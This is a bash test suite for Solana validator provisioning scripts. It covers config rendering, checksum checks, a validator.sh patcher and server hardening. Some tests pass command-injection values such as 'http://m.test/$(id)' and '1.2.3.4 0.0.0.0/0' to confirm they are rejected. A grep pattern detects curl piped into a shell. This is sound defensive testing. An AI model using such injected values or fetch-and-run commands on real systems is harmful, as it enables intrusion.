#!/usr/bin/env bash
#
# Test suite for arise.sh / ascend.sh / lib/hexis.sh. No external dependencies.
#
#   ./test/run.sh            run everything
#   ./test/run.sh patcher    run only cases whose name matches
#
# ssh/scp/gh are stubbed (test/stubs); host responses come from test/fixtures.

set -uo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
FILTER="${1:-}"
PASS=0; FAIL=0; CURRENT=""
WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

export PATH="${ROOT}/test/stubs:$PATH"
export STUB_LOG=/dev/null
# The Hexis credentials are not in the repository. Tests get made-up ones from
# the environment, and never read a real hexis.env that may sit beside the scripts.
export HEXIS_ENV_FILE="$WORK/no-hexis.env"
export HEXIS_JUP_KEY="test-jup-key"
export SOLANA_METRICS_CONFIG_ARB="host=https://metrics.test,db=d,u=u,p=test-pw"

# Fixed inputs so output is stable
ssh-keygen -q -t ed25519 -N '' -f "$WORK/key" <<<y >/dev/null 2>&1
echo '[1,2,3]' > "$WORK/id.json"
echo '[9,9,9]' > "$WORK/signer.json"
printf 'FAKE' > "$WORK/binary"

# --- assertions -------------------------------------------------------------
it()  { CURRENT="$1"; }
_ok()   { PASS=$((PASS+1)); printf '  ok   %s\n' "$CURRENT"; }
_fail() { FAIL=$((FAIL+1)); printf '  FAIL %s\n       %s\n' "$CURRENT" "$1"; }

assert_contains() {
  if grep -qF -- "$2" <<<"$1"; then _ok; else _fail "expected to find: $2"; fi
}
assert_not_contains() {
  if grep -qF -- "$2" <<<"$1"; then _fail "expected NOT to find: $2"; else _ok; fi
}
assert_eq() {
  if [[ "$1" == "$2" ]]; then _ok; else _fail "expected [$2], got [$1]"; fi
}
# file_mode <path> — permission bits in octal. GNU stat first: on Linux
# 'stat -f' is a different command that succeeds and prints something else.
file_mode() { stat -c '%a' "$1" 2>/dev/null || stat -f '%Lp' "$1"; }

# assert_order <text> <first> <second> — both are there, and the first line
# holding <first> comes before the first line holding <second>
assert_order() {
  local a b
  a=$(grep -nF -- "$2" <<<"$1" | head -1 | cut -d: -f1)
  b=$(grep -nF -- "$3" <<<"$1" | head -1 | cut -d: -f1)
  if [[ -z "$a" ]]; then _fail "expected to find: $2"
  elif [[ -z "$b" ]]; then _fail "expected to find: $3"
  elif (( a < b )); then _ok
  else _fail "expected [$2] (line $a) before [$3] (line $b)"; fi
}
assert_file_missing() {
  if [[ -e "$1" ]]; then _fail "expected $1 not to exist"; else _ok; fi
}

should_run() { [[ -z "$FILTER" || "$1" == *"$FILTER"* ]]; }

arise() { ( cd "$ROOT" && ./arise.sh "$@" ) 2>&1; }
ascend() { ( cd "$ROOT" && ./ascend.sh "$@" ) 2>&1; }
system() { ( cd "$ROOT" && ./system.sh "$@" ) 2>&1; }

# fd_host <file> <facts overrides, \n separated> <validator.sh body lines, \n separated>
# Builds the stub responses for a host: its facts, validator.sh, arb-config.toml.
fd_host() {
  local file="$1" facts="$2" body="$3"
  local base='vendor=AuthenticAMD\nfamily=25\nmodel=AMD EPYC 9254 24-Core Processor\nflags=avx2 avx512f \nglibc=2.39\nmem_gib=377\nip=9.9.9.9\ndoublezero=no\nufw=active\nagave_active=active\nagave_enabled=enabled\nfd_active=inactive\nfd_enabled=disabled\nfd_unit=no\nfd_release=\nfd_version=\nfd_config=no\nfd_signer=no\nvsh=yes'
  {
    printf '%s\n' '*echo ok*|ok'
    printf '%s\n' "*host-facts*|${facts}${facts:+\\n}${base}"
    printf '%s\n' "*cat /home/sol/validator.sh*|#!/bin/bash\\nexec agave-validator \\\\\\\\\\n    --identity /home/sol/identity.json \\\\\\\\\\n    --authorized-voter /home/sol/staked_identity.json \\\\\\\\\\n    --vote-account VoTe111 \\\\\\\\\\n    --ledger /mnt/ledger \\\\\\\\\\n    --accounts /mnt/accounts \\\\\\\\\\n    --entrypoint entrypoint.mainnet-beta.solana.com:8001 \\\\\\\\\\n    --expected-genesis-hash 5eykt4UsFv8P8NJdTREpY1vzqKqZKvdpKuc147dw2N9d \\\\\\\\\\n${body}    --limit-ledger-size"
    printf '%s\n' '*cat /home/sol/hexis/arb-config.toml*|[engine]\nsigner_path    = "/home/sol/hexis/arb_signer_keypair.json"\njupiter_token_ledger = "JUPfromAgave"\nokx_token_ledger = "OKXfromAgave"'
    printf '%s\n' '*key-info*|/home/sol/identity.json|/home/sol/unstaked_identity.json|UNSTAKEDpk\n/home/sol/staked_identity.json|/home/sol/staked_identity.json|STAKEDpk'
    printf '%s\n' '*cat /home/sol/firedancer/config.toml*|name = "fd1"\nuser = "sol"\n[paths]\n    base = "/mnt/ledger/firedancer"\n    snapshots = "/mnt/ledger/firedancer/snapshots"'
  } > "$file"
}
L='\\\\\\\\\\n'   # one validator.sh line break, as the stub file needs it
KV="    --known-validator K1 ${L}    --known-validator K2 ${L}    --known-validator K3 ${L}"
JITO="    --block-engine-url https://ny.mainnet.block-engine.jito.wtf ${L}    --commission-bps 1000 ${L}    --merkle-root-upload-authority AUTH111 ${L}    --shred-receiver-address 233.84.178.1:7733,1.2.3.4:1002${L}"
HEXIS="    --arb-config /home/sol/hexis/arb-config.toml ${L}"

# Common argument sets
arise_base=(--host 1.2.3.4 --vote-account 7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2 --network mainnet --commission-bps 0
            --jito-region frankfurt --no-auto-disks --no-xdp --dry-run)

# ---------------------------------------------------------------------------
group() { printf '\n%s\n' "$1"; }

# === lib: config rendering =================================================
if should_run "render"; then
group "lib/hexis.sh rendering"
  # shellcheck source=../lib/hexis.sh
  source "${ROOT}/lib/hexis.sh"

  out="$(hexis_render_arb_config arise.sh /home/sol/hexis /home/sol/hexis/s.json true)"

  it "renders the Hexis program id"
  assert_contains "$out" 'program_id     = "FQXqWuMPdQ7PzPu5y7eJSFBrNQ6WQL5KWzNQ6pLNBfdq"'

  it "renders the shared profit pool, which we hold no key for"
  assert_contains "$out" 'profit_wallet  = "FevX9jr7HQ43anpFpUA88M8eA1Xk22fLVqPG6YEERr4h"'

  it "renders the supplied signer path"
  assert_contains "$out" 'signer_path    = "/home/sol/hexis/s.json"'

  it "includes [flash_loan] by default"
  assert_contains "$out" 'marginfi_account = "93rXRLxa3nJ6WkEbsxHCPS6doffoVf4yXb8hxWaphPsw"'

  it "includes [control] when control is on"
  assert_contains "$out" 'bind = "0.0.0.0:18082"'

  it "omits [control] when control is off"
  assert_not_contains "$(hexis_render_arb_config x /h /s.json false)" '[control]'

  it "omits [flash_loan] when the marginfi account is empty"
  assert_not_contains "$(HEXIS_MARGINFI_ACCOUNT='' hexis_render_arb_config x /h /s.json true)" 'marginfi_account'

  it "omits signer_path when no signer is known"
  assert_not_contains "$(hexis_render_arb_config x /h '' true)" 'signer_path'

  # base_mints and marginfi_banks are positional: entry N of one maps to entry N
  # of the other. A mismatch in count is a silent misconfiguration on chain.
  it "has one marginfi bank per base mint"
  assert_eq "$(tr -cd ',' <<<"$HEXIS_BASE_MINTS" | wc -c | tr -d ' ')" \
            "$(tr -cd ',' <<<"$HEXIS_MARGINFI_BANKS" | wc -c | tr -d ' ')"

  it "quotes and splits comma lists"
  assert_eq "$(hexis_toml_list 'a, b,c')" '"a", "b", "c"'

  it "renders arb-enable.sh with the ledger path"
  assert_contains "$(hexis_render_arb_enable /home/sol/hexis /mnt/ledger)" 'LEDGER=/mnt/ledger'

  it "renders arb-enable.sh with the OKX token ledger"
  assert_contains "$(hexis_render_arb_enable /home/sol/hexis /mnt/ledger)" \
    'arb okx-token-ledger set FZ2tnmpsGG2JxruyAPRrSBFARGAQtcVvTmt8z83kM5yC'

  # Run the rendered script against fake binaries: one whose `arb set` still
  # has --program-size (<= v4.3.0) and one where it is gone (v4.3.2+concorde.1+).
  # Each records the calls it gets and rejects --program-size like clap would.
  fake_validator() {
    local dir="$1" has_flag="$2"
    mkdir -p "$dir"
    cat > "$dir/agave-validator" <<FAKE
#!/usr/bin/env bash
if [[ "\$*" == "arb set --help" ]]; then
  echo "        --enabled <BOOL>"
  $has_flag && echo "        --program-size <BYTES>"
  exit 0
fi
echo "\$*" >> "$dir/calls"
if [[ "\$*" == *--program-size* ]] && ! $has_flag; then
  echo "error: Found argument '--program-size' which wasn't expected" >&2
  exit 1
fi
FAKE
    chmod +x "$dir/agave-validator"
    hexis_render_arb_enable "$dir" /mnt/ledger > "$dir/arb-enable.sh"
  }

  fake_validator "$WORK/arb-new" false
  out="$(bash "$WORK/arb-new/arb-enable.sh" 2>&1)"; rc=$?
  it "arb-enable.sh succeeds on a release without --program-size"
  assert_eq "$rc" "0"

  it "arb-enable.sh skips --program-size when the release lacks it"
  assert_not_contains "$(cat "$WORK/arb-new/calls")" "--program-size"

  it "arb-enable.sh still reaches arb get on a release without --program-size"
  assert_contains "$(cat "$WORK/arb-new/calls")" "--ledger /mnt/ledger arb get"

  fake_validator "$WORK/arb-old" true
  out="$(bash "$WORK/arb-old/arb-enable.sh" 2>&1)"; rc=$?
  it "arb-enable.sh succeeds on a release that has --program-size"
  assert_eq "$rc" "0"

  it "arb-enable.sh sets --program-size when the release has it"
  assert_contains "$(cat "$WORK/arb-old/calls")" "arb set --program-size $HEXIS_PROGRAM_SIZE"
fi

# === lib: checksum verification ============================================
if should_run "checksum"; then
group "lib/hexis.sh checksum verification"
  source "${ROOT}/lib/hexis.sh"
  d="$WORK/ck"; mkdir -p "$d"; printf 'payload' > "$d/asset"

  printf '%s  asset\n' "$(shasum -a 256 "$d/asset" | awk '{print $1}')" > "$d/checksums.txt"
  it "accepts a matching checksum"
  out="$(hexis_verify_checksum "$d" asset 2>&1)"; rc=$?
  assert_eq "$rc" "0"

  printf '%s  asset\n' "0000000000000000000000000000000000000000000000000000000000000000" > "$d/checksums.txt"
  it "rejects a mismatched checksum"
  out="$(hexis_verify_checksum "$d" asset 2>&1)"; rc=$?
  assert_eq "$rc" "1"

  it "reports what it expected and got"
  assert_contains "$out" "Checksum mismatch for asset"

  printf '%s *asset\n' "$(shasum -a 256 "$d/asset" | awk '{print $1}')" > "$d/checksums.txt"
  it "reads a binary-mode line (hash *name)"
  out="$(hexis_verify_checksum "$d" asset 2>&1)"; rc=$?
  assert_eq "$rc" "0"

  printf '%s  something-else\n' "$(shasum -a 256 "$d/asset" | awk '{print $1}')" > "$d/checksums.txt"
  it "refuses an asset the checksum file does not list"
  out="$(hexis_verify_checksum "$d" asset 2>&1)"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$out" "has no entry for asset"

  rm -f "$d/checksums.txt"
  it "refuses an asset from a release with no checksum file"
  out="$(hexis_verify_checksum "$d" asset 2>&1)"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$out" "No checksums.txt in the release"

  printf '%s  asset\n' "$(shasum -a 256 "$d/asset" | awk '{print $1}')" > "$d/checksums.txt"
  printf '%s  asset\n' "1111111111111111111111111111111111111111111111111111111111111111" > "$d/other-checksums.txt"
  it "refuses when two checksum files disagree"
  out="$(hexis_verify_checksum "$d" asset 2>&1)"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$out" "disagree about asset"
  rm -f "$d/other-checksums.txt"

  # Regression: these echo a path for command substitution, so their logging
  # must go to stderr or the caller ends up with a corrupted path.
  it "hexis_download_validator emits only a path on stdout"
  path="$(hexis_download_validator v1.0 "$WORK/dl" 2>/dev/null)"
  assert_eq "$path" "$WORK/dl/agave-validator-linux-amd64"
fi

# === ascend: validator.sh patcher ==========================================
if should_run "patcher"; then
group "ascend.sh validator.sh patcher"
  patcher="$WORK/patcher.sh"
  sed -n "/^PATCHER=\$(cat <<'AWKEOF'\$/,/^AWKEOF\$/p" "$ROOT/ascend.sh" | sed '1d;$d' > "$patcher"
  if [[ ! -s "$patcher" ]]; then
    it "extracts the patcher from ascend.sh"; _fail "could not extract PATCHER block"
  else
    export HEXIS_DIR=/home/sol/hexis METRICS='host=https://m,p=pw' SIGVERIFY=2

    run_patcher() { ( cd "$WORK" && VALIDATOR_SH="$1" bash "$patcher" >/dev/null 2>"$WORK/err" ); }

    # A Jito validator.sh as arise.sh generates it: bare binary name, PATH line
    cat > "$WORK/bare.sh" <<'EOF'
#!/bin/bash
PATH=/home/sol/.local/share/solana/install/releases/active_release/bin:/usr/bin
exec agave-validator \
    --identity /home/sol/identity.json \
    --ledger /mnt/ledger \
    --limit-ledger-size
EOF
    run_patcher bare.sh; rc=$?
    result="$(cat "$WORK/bare.sh.ascend-new" 2>/dev/null)"

    it "patches a bare exec target to the hexis symlink"
    assert_contains "$result" 'exec /home/sol/hexis/agave-validator \'

    it "puts the hexis dir first on PATH"
    assert_contains "$result" 'PATH=/home/sol/hexis:/home/sol/.local'

    it "exports the arb metrics config"
    assert_contains "$result" 'export SOLANA_METRICS_CONFIG_ARB="host=https://m,p=pw"'

    it "adds --arb-config"
    assert_contains "$result" '--arb-config /home/sol/hexis/arb-config.toml \'

    it "adds --tvu-shred-sigverify-threads"
    assert_contains "$result" '--tvu-shred-sigverify-threads 2 \'

    it "preserves the original flags"
    assert_contains "$result" '--identity /home/sol/identity.json'

    it "produces a script that parses"
    bash -n "$WORK/bare.sh.ascend-new" 2>/dev/null && _ok || _fail "output is not valid bash"

    # Absolute exec target, no PATH line
    cat > "$WORK/abs.sh" <<'EOF'
#!/bin/bash
exec /home/sol/.local/share/solana/install/active_release/bin/agave-validator \
    --identity /home/sol/identity.json \
    --ledger /mnt/ledger
EOF
    run_patcher abs.sh
    result="$(cat "$WORK/abs.sh.ascend-new" 2>/dev/null)"

    it "rewrites an absolute exec target"
    assert_contains "$result" 'exec /home/sol/hexis/agave-validator \'

    it "inserts a PATH export when there is no PATH line"
    assert_contains "$result" 'export PATH="/home/sol/hexis:$PATH"'

    # A one-line exec cannot have flags appended safely
    printf '#!/bin/bash\nexec agave-validator --identity /i.json --ledger /mnt/ledger\n' > "$WORK/oneline.sh"
    run_patcher oneline.sh; rc=$?

    it "refuses a single-line exec rather than mangling it"
    assert_eq "$rc" "4"

    it "leaves no partial rewrite behind after refusing a single-line exec"
    assert_file_missing "$WORK/oneline.sh.ascend-new"

    # No exec line at all
    printf '#!/bin/bash\nagave-validator --ledger /mnt/ledger\n' > "$WORK/noexec.sh"
    run_patcher noexec.sh; rc=$?

    it "refuses a script with no exec line"
    assert_eq "$rc" "4"

    it "leaves no partial rewrite behind after refusing a script with no exec"
    assert_file_missing "$WORK/noexec.sh.ascend-new"
  fi
fi

# === clients and the security model ========================================
if should_run "client"; then
group "clients and security model"
  F="$ROOT/test/fixtures"
  source "${ROOT}/lib/hexis.sh"
  PK=7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2
  cl_base=(--host 1.2.3.4 --vote-account "$PK" --network mainnet --commission-bps 0
           --jito-region frankfurt --no-auto-disks --dry-run
           --ssh-key "$WORK/key" --identity "$WORK/id.json")

  out="$(arise "${cl_base[@]}" --no-xdp)"

  it "jito is the default client and builds from the public repo over https"
  assert_contains "$out" "CLIENT_REPO=https://github.com/jito-foundation/jito-solana.git"

  it "jito gets the Block Engine flags"
  assert_contains "$out" "--block-engine-url https://frankfurt.mainnet.block-engine.jito.wtf"

  it "the shred receivers are the Jito region and DoubleZero, nothing else"
  assert_contains "$out" "--shred-receiver-address 64.130.50.14:1002,233.84.178.1:7733 \\"

  it "jito on mainnet gets the tip programs and merkle authority Jito publishes"
  assert_contains "$out" "--tip-payment-program-pubkey T1pyyaTNZsKv2WcRAB8oVnk93mLJw2XzjtVYqCsaHqt \\"
  assert_contains "$out" "--tip-distribution-program-pubkey 4R3gSG8BpU4t19KYj8CfnbtRpnT8gtk4dvTHxVRwc2r7 \\"
  assert_contains "$out" "--merkle-root-upload-authority 8F4jGUmxF36vQ6yabnsxX6AQVXdKBhs8kGSUuRKSg8Xt \\"

  it "the Agave and Firedancer paths name the same merkle authority"
  assert_eq "$(grep -c "JITO_MERKLE_AUTHORITY_MAINNET=\"$(sed -n 's/^FD_TIP_DISTRIBUTION_AUTHORITY="\(.*\)"$/\1/p' "$ROOT/lib/firedancer.sh")\"" "$ROOT/arise.sh")" "1"

  it "finishes a package install an earlier run was cut off in, before asking apt for anything"
  assert_order "$out" "dpkg --configure -a" "apt-get update -y"

  it "the build finds libclang where the host has it, with no LLVM version written in"
  assert_contains "$out" 'LIBCLANG_PATH=$(llvm-config --libdir'
  assert_not_contains "$out" "LIBCLANG_PATH=/usr/lib/llvm-18/lib"

  it "exempts the address the run comes from before fail2ban is installed"
  assert_order "$out" 'ignoreip = 127.0.0.1/8 ::1 ${OPERATOR_ADDR}' "apt-get update -y"
  assert_contains "$out" 'fail2ban-client unban "$OPERATOR_ADDR"'

  # The line that reads the address out of a process environment, run on a scratch file
  operator_read="$(grep -m1 '^  OPERATOR_ADDR=\$(tr ' <<<"$out")"
  operator_check="$(grep -m1 '^if printf .*OPERATOR_ADDR.* grep -Eq' <<<"$out")"
  environ_file="$(mktemp)"
  printf 'HOME=/root\0SSH_CONNECTION=203.0.113.7 5000 10.0.0.1 22\0LANG=C\0' > "$environ_file"
  it "reads the address from SSH_CONNECTION of the process that holds it"
  assert_contains "$operator_read" '"/proc/${WALK_PID}/environ"'
  # shellcheck disable=SC2034  # OPERATOR_ADDR is set by the eval'd line
  assert_eq "$(eval "${operator_read//\"\/proc\/\$\{WALK_PID\}\/environ\"/\"\$environ_file\"}"; echo "$OPERATOR_ADDR")" "203.0.113.7"
  rm -f "$environ_file"
  it "takes only an address"
  accepts_addr() { ( OPERATOR_ADDR="$1"; eval "${operator_check} echo yes; else echo no; fi" ); }
  assert_eq "$(accepts_addr 203.0.113.7)" "yes"
  assert_eq "$(accepts_addr 2001:db8::7)" "yes"
  assert_eq "$(accepts_addr '1.2.3.4 0.0.0.0/0')" "no"
  assert_eq "$(accepts_addr '')" "no"

  it "apt is only run for base packages that are missing"
  assert_order "$out" 'if [ -z "$MISSING" ]; then' 'apt-get update -y'
  assert_contains "$out" 'apt-get install -y $MISSING'

  it "chrony is not restarted when it already uses the server"
  assert_contains "$out" 'echo "chrony already uses ${NTP_SERVER} — not restarted"'

  it "rust is not updated on every run"
  assert_not_contains "$out" "rustup update"

  it "sshd is not reloaded when the hardening is already in place"
  assert_contains "$out" 'if cmp -s "$BACKUP" "$DROPIN" && [ -z "$MAIN_BACKUP" ]; then SSH_CHANGED=false; fi'

  # The lines that decide whether sshd_config needs the Include at its top, run on scratch files
  sshd_dir="$(mktemp -d)"
  first_directive="$(printf '%s\n' "$out" | grep -m1 '^FIRST_DIRECTIVE=')"
  include_test="$(printf '%s\n' "$out" | grep -m1 "^if ! grep -Eqi .*Include.*FIRST_DIRECTIVE")"
  # shellcheck disable=SC2034  # MAIN is read by the eval'd lines
  needs_include() { ( MAIN="$1"; eval "$first_directive"; eval "${include_test} echo needed; else echo fine; fi" ); }
  printf '%s\n' '# comment' 'PermitRootLogin yes' 'PasswordAuthentication yes' '' 'Include /etc/ssh/sshd_config.d/*.conf' > "$sshd_dir/provider"
  printf '%s\n' '# comment' '' 'Include /etc/ssh/sshd_config.d/*.conf' 'PasswordAuthentication yes' > "$sshd_dir/stock"
  it "an sshd_config with settings above its Include gets the Include put first"
  assert_eq "$(needs_include "$sshd_dir/provider")" "needed"
  it "one whose first setting is the Include is left alone"
  assert_eq "$(needs_include "$sshd_dir/stock")" "fine"
  rm -rf "$sshd_dir"

  it "a host without perch is not asked for perch's version, which would end the step"
  assert_order "$out" 'if command -v perch >/dev/null 2>&1; then' 'PERCH_HAVE=$(perch --version'

  it "perch that is already installed is not installed again"
  assert_order "$out" 'is already installed — the installer was not run' 'bash "$WORK/install.sh" --version'

  it "nothing writes mostly_confirmed_threshold any more"
  assert_not_contains "$out" "mostly_confirmed_threshold"

  mirrors="$(sed -n 's/^FD_SNAPSHOT_MIRROR="\(.*\)"$/\1/p' "$ROOT/lib/firedancer.sh")"
  it "a mainnet Jito host gets its first snapshot from the mirror, vouched for by its known validators"
  assert_contains "$out" "Step 16: Fetching the first snapshot from ${mirrors//,/, then }"
  assert_contains "$out" "echo 'allow_list = [ \"7Np41oeYqPefeNQEHSv1UDhYrehxin3NStELsSKCT4K2\", "
  assert_contains "$out" 'PF_CONFIG="$PF_KNOWN"'
  assert_contains "$out" "PF_MIRROR=\"${mirrors}\""

  it "and never under a validator that is running"
  assert_order "$out" 'if systemctl is-active --quiet sol 2>/dev/null; then' 'PF_MIRROR='

  it "a failed download is left to the validator, and says so in its own words"
  assert_contains "$out" "pf_main || echo \"snapshot pre-download: failed — the validator downloads its own when it starts\""
  assert_not_contains "$out" "Firedancer downloads from its peers"

  it "--no-snapshot-prefetch leaves the first snapshot to the validator"
  nsp="$(arise "${cl_base[@]}" --no-xdp --no-snapshot-prefetch)"
  assert_contains "$nsp" "Step 16: Skipping the snapshot from a mirror"
  assert_not_contains "$nsp" "PF_MIRROR="

  it "--snapshot-mirror names the mirrors, and takes only https addresses"
  assert_contains "$(arise "${cl_base[@]}" --no-xdp --snapshot-mirror https://m.test/mainnet)" 'PF_MIRROR="https://m.test/mainnet"'
  nsp="$(arise "${cl_base[@]}" --no-xdp --snapshot-mirror 'http://m.test/$(id)')"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$nsp" "--snapshot-mirror must be https:// URLs"

  it "jito is not pointed at BAM unless asked"
  assert_not_contains "$out" "--bam-url"

  bam_out="$(arise "${cl_base[@]}" --no-xdp --bam)"
  it "--bam adds the BAM node of the Jito region, after the Block Engine flags it keeps"
  assert_contains "$bam_out" "    --bam-url http://fra.mainnet.bam.jito.wtf \\"
  assert_order "$bam_out" "--block-engine-url https://frankfurt.mainnet.block-engine.jito.wtf" "--bam-url http://fra.mainnet.bam.jito.wtf"
  assert_contains "$bam_out" "--shred-receiver-address 64.130.50.14:1002,233.84.178.1:7733 \\"

  it "--bam-url names the node itself"
  assert_contains "$(arise "${cl_base[@]}" --no-xdp --bam-url http://ams.mainnet.bam.jito.wtf)" "    --bam-url http://ams.mainnet.bam.jito.wtf \\"

  it "--bam-url takes nothing that is not a plain http(s) address"
  bam_bad="$(arise "${cl_base[@]}" --no-xdp --bam-url 'http://x.test/$(id)')"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$bam_bad" "--bam-url must be http(s)://<host>[:port]"

  it "--bam is refused for plain Agave, which has no --bam-url"
  bam_bad="$(arise "${cl_base[@]}" --no-xdp --client agave --client-version v4.4.1 --bam)"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$bam_bad" "--bam needs --client jito or firedancer: agave has no BAM"

  it "--bam with --client firedancer is FireBAM, which takes a binary you built and no Hexis release"
  bam_bad="$(arise "${cl_base[@]}" --client firedancer --fd-tag v1.2.3 --bam)"; rc=$?
  assert_eq "$rc" "1"
  assert_contains "$bam_bad" "FireBAM has no prebuilt releases"
  assert_contains "$(arise "${cl_base[@]}" --client firedancer --bam)" "--fd-build <tag> builds jito-foundation/firebam on the server, or build it yourself and pass --fd-binary <path>"

  tn_out="$(STUB_RESPONSES=$F/host-fresh.responses arise --host 1.2.3.4 --vote-account "$PK" --network testnet \
        --jito-region dallas --no-auto-disks --no-xdp --dry-run --ssh-key "$WORK/key" --identity "$WORK/id.json")"
  it "--bam on testnet uses the testnet node of the region"
  assert_contains "$(STUB_RESPONSES=$F/host-fresh.responses arise --host 1.2.3.4 --vote-account "$PK" --network testnet \
        --jito-region dallas --no-auto-disks --no-xdp --dry-run --ssh-key "$WORK/key" --identity "$WORK/id.json" --bam)" \
    "    --bam-url http://dfw.testnet.bam.jito.wtf \\"

  it "testnet gets no snapshot from the mirror, which holds mainnet only"
  assert_not_contains "$tn_out" "Step 16"

  it "jito on testnet gets the testnet Block Engine and shred receiver"
  assert_contains "$tn_out" "--block-engine-url https://dallas.testnet.block-engine.jito.wtf \\"
  assert_contains "$tn_out" "--shred-receiver-address 141.98.218.12:1002 \\"

  it "and the testnet tip programs and merkle authority, not the mainnet ones"
  assert_contains "$tn_out" "--tip-payment-program-pubkey GJHtFqM9agxPmkeKjHny6qiRKrXZALvvFGiKf11QE7hy \\"
  assert_contains "$tn_out" "--tip-distribution-program-pubkey DzvGET57TAgEDxvm3ERUM4GNcsAJdqjDLCne9sdfY4wf \\"
  assert_contains "$tn_out" "--merkle-root-upload-authority 7T4inmPmtNBX3MhLwJ9hFsSMnGJYYkKioVABSNTWVRuS \\"
  assert_not_contains "$tn_out" "T1pyyaTNZsKv2WcRAB8oVnk93mLJw2XzjtVYqCsaHqt"

  it "testnet takes no DoubleZero receiver and a commission of 0 unless one is given"
  assert_not_contains "$tn_out" "233.84.178.1"
  assert_contains "$tn_out" "--commission-bps 0 \\"

  it "a testnet validator.sh still parses, with the Jito flags inside the one command"
  tn_vsh="$(printf '%s\n' "$tn_out" | sed -n '/^#!\/bin\/bash$/,/--full-rpc-api$/p')"
  assert_contains "$tn_vsh" "--full-rpc-api"
  assert_eq "$(printf '%s\n' "$tn_vsh" | bash -n 2>&1 && echo parses)" "parses"
  assert_eq "$(printf '%s\n' "$tn_vsh" | grep -c '^exec ')" "1"

  it "agave on testnet gets no Jito flags"
  assert_not_contains "$(STUB_RESPONSES=$F/host-fresh.responses arise --host 1.2.3.4 --vote-account "$PK" --network testnet --client agave \
        --no-auto-disks --no-xdp --dry-run --ssh-key "$WORK/key" --identity "$WORK/id.json")" "--block-engine-url"

  it "rustup is a pinned release checked against a recorded checksum, never piped into a shell"
  assert_eq "$(grep -cE 'curl[^|]*\|[[:space:]]*(sh|bash)([[:space:]]|$)' "$ROOT/arise.sh" "$ROOT/ascend.sh" "$ROOT/reawaken.sh" "$ROOT/system.sh" "$ROOT"/lib/*.sh | awk -F: '{n+=$2} END {print n}')" "0"
  assert_contains "$out" "static.rust-lang.org/rustup/archive/\${RUSTUP_VERSION}/"
  assert_contains "$out" "sha256sum -c -"
  assert_order "$out" "sha256sum -c -" '"$RUSTUP_TMP/rustup-init" -y'

  it "RPC stays on localhost and out of gossip"
  assert_contains "$out" "--private-rpc"

  it "no public RPC address is advertised"
  assert_not_contains "$out" "--public-rpc-address"

  it "the port range is the 26 ports Agave 4 needs"
  assert_contains "$out" "--dynamic-port-range 8000-8026"

  it "the firewall opens that range and not 8000-10000"
  assert_contains "$out" "FIREWALL_PORT_RANGE=8000:8026"

  it "the old wide firewall rule is removed"
  assert_contains "$out" "ufw delete allow 8000:10000/tcp"

  it "no GitHub key is copied to the server"
  assert_not_contains "$out" "IdentityFile ~/.ssh/github_key"

  it "a GitHub key left by an older run is reported"
  assert_contains "$out" "delete it and revoke it on GitHub"

  it "jag-snap is not set up"
  assert_not_contains "$out" "docker run"

  it "sol's old sudo access is revoked"
  assert_contains "$out" 'rm -f "/etc/sudoers.d/$SOL_USER"'

  it "sshd is hardened through a drop-in that is checked before reload"
  assert_contains "$out" 'DROPIN="$DROPIN_DIR/00-arise.conf"'

  it "root login is turned off by default"
  assert_contains "$out" "PERMIT_ROOT_LOGIN=no"

  it "--keep-root-login keeps key-only root login"
  assert_contains "$(arise "${cl_base[@]}" --no-xdp --keep-root-login)" "PERMIT_ROOT_LOGIN=prohibit-password"

  it "CPU mitigations stay on unless asked"
  assert_contains "$out" "DISABLE_CPU_MITIGATIONS=false"

  it "no script is written to /tmp on the server"
  assert_not_contains "$out" "/tmp/_setup_script"

  it "perch is installed by default"
  assert_contains "$out" "Installing perch watchtower"

  # The part of the perch step that gives it this machine's [[hosts]] entry,
  # lifted from the script a dry run prints and run against scratch files.
  ne_dir="$(mktemp -d)"; mkdir "$ne_dir/bin"
  ne_block="$(printf '%s\n' "$out" | sed -n '/^  HOSTS_NOTE="no \[\[hosts\]\]/,/^    HOSTS_NOTE="\[\[hosts\]\] entry in the starter/p' \
    | sed "s|/etc/default/prometheus-node-exporter|$ne_dir/defaults|")"
  # The lifted script is written for GNU sed. BSD sed wants an argument after -i.
  printf '#!/bin/sh\nif [ "$1" = "-i" ] && ! /usr/bin/sed --version >/dev/null 2>&1; then shift; exec /usr/bin/sed -i "" "$@"; fi\nexec /usr/bin/sed "$@"\n' > "$ne_dir/bin/sed"
  printf '#!/bin/sh\necho "$@" >> "%s/systemctl.calls"\n' "$ne_dir" > "$ne_dir/bin/systemctl"
  printf '#!/bin/sh\necho "$@" >> "%s/apt.calls"\n[ -n "$APT_FAILS" ] && exit 100\nprintf "#!/bin/sh\\n" > "%s/bin/prometheus-node-exporter"; chmod +x "%s/bin/prometheus-node-exporter"\n' \
    "$ne_dir" "$ne_dir" "$ne_dir" > "$ne_dir/bin/apt-get"
  # A host with a ledger disk and no separate accounts disk
  printf '#!/bin/sh\n[ "$2" = "/mnt/ledger" ]\n' > "$ne_dir/bin/mountpoint"
  chmod +x "$ne_dir/bin/sed" "$ne_dir/bin/systemctl" "$ne_dir/bin/apt-get" "$ne_dir/bin/mountpoint"
  NE_WANT_ARGS='ARGS="--web.listen-address=127.0.0.1:9100 --collector.filesystem.mount-points-exclude=^/(dev|proc|run|sys|media|var/lib/docker/.+|var/lib/containers/storage/.+)($|/)"'
  ne_starter() { printf '%s\n' '[[validators]]' 'label = "val-1"' '' '[digest]' 'enabled = false' > "$ne_dir/new.toml"; }
  # shellcheck disable=SC2034  # NEW and PERCH_LABEL are read by the lifted script
  ne_run() { ( PATH="$ne_dir/bin:$PATH"; NEW="$ne_dir/new.toml"; PERCH_LABEL="val-1"; eval "$ne_block
  fi"; echo "$HOSTS_NOTE" ); }

  it "the dry run shows the step that gives perch this machine's [[hosts]] entry"
  assert_contains "$ne_block" "prometheus-node-exporter"

  ne_starter; printf '%s\n' '# defaults' 'ARGS=""' > "$ne_dir/defaults"
  ne_out="$(ne_run)"
  it "a fresh install gets node_exporter, answering on loopback only"
  assert_contains "$(cat "$ne_dir/apt.calls")" "install -y --no-install-recommends prometheus-node-exporter"
